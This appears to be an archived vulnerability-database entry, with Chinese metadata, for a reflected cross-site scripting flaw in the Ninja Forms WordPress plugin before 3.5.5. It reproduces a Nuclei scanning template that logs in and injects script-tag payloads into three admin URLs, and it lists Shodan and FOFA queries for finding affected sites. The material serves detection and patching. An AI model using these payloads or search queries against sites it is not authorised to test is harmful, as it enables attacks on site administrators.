---
title: 'ninja-forms-xss: Ninja Forms < 3.5.5 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ninjaforms
product: Ninja Forms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ninja-forms-xss.yaml
biupoc_url: https://poc.biu.life/ti/2SOt4IqTGR1VLe4WFwqefXShAwMN3KOATCyI7H0su8ny71vD9RUQHlhGZRxxEtnOT4zas5QyUUWLECydaN4a7T4lyJbgfBDuma26DqDV
references:
- https://wpscan.com/vulnerability/ba6fa3d6-e3f7-449a-bd78-d57c26a67aa6/
- https://wpscan.com/plugin/ninja-forms/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ninja-forms-xss.yaml
- https://ninjaforms.com/changelog/
- https://patchstack.com/database/vulnerability/ninja-forms/wordpress-ninja-forms-plugin-3-6-25-reflected-cross-site-scripting-xss-vulnerability
---

# ninja-forms-xss: Ninja Forms < 3.5.5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2SOt4IqTGR1VLe4WFwqefXShAwMN3KOATCyI7H0su8ny71vD9RUQHlhGZRxxEtnOT4zas5QyUUWLECydaN4a7T4lyJbgfBDuma26DqDV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ninja Forms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Ninja Forms WordPress plugin before 3.5.5 does not escape an URL before outputting it back in an attribute, leading to a Reflected Cross-Site Scripting which could be used against high privilege users such as admin

## PoC

```yaml
id: ninja-forms-xss

info:
  name: Ninja Forms < 3.5.5 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    The Ninja Forms WordPress plugin before 3.5.5 does not escape an URL before outputting it back in an attribute, leading to a Reflected Cross-Site Scripting which could be used against high privilege users such as admin
  impact: |
    Attackers can potentially exploit this XSS vulnerability to gain unauthorized access to sensitive information.
  remediation: |
    Update the plugin to Latest version. Fixed in 3.5.5.
  reference:
    - https://wpscan.com/vulnerability/ba6fa3d6-e3f7-449a-bd78-d57c26a67aa6/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-80
    cpe: cpe:2.3:a:ninjaforms:ninja_forms:*:*:*:*:*:wordpress:*:*
  metadata:
    max-request: 5
    vendor: ninjaforms
    product: ninja_forms
    framework: wordpress
    fofa-query: body="/wp-content/plugins/ninja-forms"
    publicwww-query: /wp-content/plugins/ninja-forms/
    shodan-query: http.html:"/wp-content/plugins/ninja-forms/"
  tags: cve2021,wp,wordpress,wp-plugin,ninja-forms,xss,authenticated,vuln

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_1
        words:
          - "/wp-content/plugins/ninja-forms"
        internal: true

  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In

    matchers:
      - type: status
        status:
          - 302
        internal: true

  - raw:
      - |
        GET /{{path}} HTTP/1.1
        Host: {{Hostname}}

    payloads:
      path:
        - wp-admin/admin.php?page=nf-settings&"><script>alert(/document.domain/)</script>
        - wp-admin/admin.php?page=nf-import-export&"><script>alert(/document.domain/)</script>
        - wp-admin/edit.php?post_status=all&post_type=nf_sub&form_id=1&"><script>alert(/document.domain/)</script>

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(/document_domain/)</script>'

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a004730450220351752fafef8adba87432eceea58964d2ae0ee6245d0e5fd3705fa2c386928a8022100863c7207058e460b9f41193377c05422b3ef12f8321dce26b5af7f340ea5a20c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ninja-forms-xss-ninja-forms-3-5-5-cross-site-scripting.yaml`](../../pocs/2025/2025_ninja-forms-xss-ninja-forms-3-5-5-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/ba6fa3d6-e3f7-449a-bd78-d57c26a67aa6/
- https://wpscan.com/plugin/ninja-forms/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ninja-forms-xss.yaml
- https://ninjaforms.com/changelog/
- https://patchstack.com/database/vulnerability/ninja-forms/wordpress-ninja-forms-plugin-3-6-25-reflected-cross-site-scripting-xss-vulnerability
